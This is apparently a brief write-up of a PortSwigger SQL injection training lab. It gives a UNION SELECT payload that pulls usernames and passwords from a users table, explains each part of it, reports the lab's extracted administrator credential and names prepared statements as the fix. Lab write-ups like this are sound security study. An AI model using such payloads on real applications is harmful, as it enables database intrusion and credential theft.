# PortSwigger SQLi Lab 05 — Retrieve Data from Other Tables

- **Lab:** SQL injection UNION attack, retrieving data from other tables
- **Original query:** 2 columns (id, name)
- **Payload:** `'+UNION+SELECT+username,password+FROM+users--`
- **Why it works:**
  - `'` closes the category string
  - `UNION SELECT username,password FROM users` appends a 2-column query
  - `--` comments out `' AND released = 1`
- **Result:** Extracted `administrator` / `4kxzy4obtlbq0ynactc` and logged in.
- **Fix:** Parameterized queries / prepared statements.
